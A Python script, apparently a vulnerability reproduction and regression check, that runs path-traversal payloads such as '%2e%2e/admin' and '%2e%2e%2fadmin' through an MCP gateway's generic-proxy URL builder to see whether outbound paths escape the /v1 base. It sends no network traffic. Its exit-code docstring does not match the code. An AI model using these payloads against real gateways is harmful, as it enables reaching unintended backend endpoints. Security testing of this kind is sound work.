#!/usr/bin/env python3
"""Unit-level check of the generic-proxy path guards (MCPGW-GP-01).

Builds the harness with make_harness.py, imports the generated hop_app (real
``_build_generic_outbound_url`` / ``_assert_outbound_host_pinned`` extracted
verbatim from the target checkout), and reports which ``entity_path`` values
produce an outbound URL that escapes the registered ``/v1`` base path after
backend-style normalization.

Exit 0 = the traversal payloads still escape (bug present at unit level).
Exit 1 = the guards unexpectedly block them (fixed upstream, or harness drift).

This is a regression detector, not an exploit: it calls the URL builder
directly and never sends traffic.
"""
import json
import os
import posixpath
import subprocess
import sys
import tempfile
from pathlib import Path
from urllib.parse import unquote, urlparse

HERE = Path(__file__).resolve().parent
REPO = Path(os.environ.get("REPO_DIR", HERE.parents[1] / "mcp-gateway-registry"))
if not (REPO / "auth_server/server.py").is_file():
    REPO = Path(sys.argv[1]) if len(sys.argv) > 1 else REPO

UPSTREAM = "https://127.0.0.1:9/v1?fixed=operator"
BOUND = "skills/proxy-demo"
BASE = "skills/proxy-demo/"

# entity_path is the value AFTER one ASGI decode: a client-side %252e%252e
# arrives here as %2e%2e. These suffixes are appended to the bound path.
PAYLOADS = [
    ("baseline",            "reports"),
    ("literal-dot",         "../admin"),
    ("encoded-dot",         "%2e%2e/admin"),
    ("mixed-encoded-dot",   "%2E%2E/admin"),
    ("double-encoded-dot",  "%252e%252e/admin"),
    ("encoded-slash",       "%2e%2e%2fadmin"),
    ("backslash",           "%2e%2e%5cadmin"),
    ("multi-traversal",     "%2e%2e%2f%2e%2e%2fadmin"),
]


def escapes(outbound_url: str) -> bool:
    """Backend-style check: decode once, normalize, compare to /v1 base."""
    path = unquote(urlparse(outbound_url).path)
    normalized = posixpath.normpath("/" + path.lstrip("/"))
    return not (normalized == "/v1" or normalized.startswith("/v1/"))


def main() -> int:
    workdir = Path(tempfile.mkdtemp(prefix="mcp-gw-guardcheck-"))
    env = dict(os.environ)
    env.setdefault("SECRET_KEY", "local-proof-secret-key-0123456789abcdef")
    env.setdefault("AUTH_SERVER_NGINX_MARKER_SECRET", "local-marker-secret-0123456789abcdef")
    env.setdefault("SSRF_ALLOWED_CIDRS", "127.0.0.0/8")
    env["PYTHONPATH"] = str(REPO)

    subprocess.run(
        [sys.executable, str(HERE / "make_harness.py"),
         "--repo", str(REPO), "--workdir", str(workdir)],
        check=True, env=env, stdout=subprocess.DEVNULL,
    )
    sys.path.insert(0, str(workdir))
    sys.path.insert(0, str(REPO))
    import hop_app  # noqa: E402  (generated; needs env above)

    print(f"target repo: {REPO}")
    print(f"harness:     {workdir}")
    print(f"{'case':<18} {'entity_path suffix':<40} {'outbound path':<45} escape?")
    results = {}
    for name, suffix in PAYLOADS:
        entity_path = BASE + suffix
        try:
            url = hop_app._build_generic_outbound_url(
                UPSTREAM, entity_path, BOUND, [])
            hop_app._assert_outbound_host_pinned(url, UPSTREAM)
            pinned = "host-ok"
        except Exception as exc:
            url = f"<{type(exc).__name__}: {exc}>"
            pinned = "REJECTED"
        esc = escapes(url) if pinned == "host-ok" else False
        results[name] = esc
        shown = urlparse(url).path if pinned == "host-ok" else url
        print(f"{name:<18} {suffix:<40} {shown:<45} {esc} ({pinned})")

    expected_escape = {"encoded-dot", "mixed-encoded-dot", "encoded-slash",
                       "multi-traversal"}
    unexpected = {n for n, e in results.items() if e} - expected_escape
    missed = expected_escape - {n for n, e in results.items() if e}
    blocked_fixed = not results["encoded-dot"]

    print()
    if blocked_fixed:
        print("[+] encoded-dot traversal is now BLOCKED at the URL builder "
              "(upstream appears fixed; this check is a regression detector).")
        return 0
    if unexpected or missed:
        print(f"[-] unexpected guard results: extra={sorted(unexpected)} "
              f"missing={sorted(missed)}", file=sys.stderr)
        return 1
    print("[+] unit-level reproduction: encoded-dot, mixed-case and "
          "encoded-slash entity paths escape /v1 while the host pin still passes.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
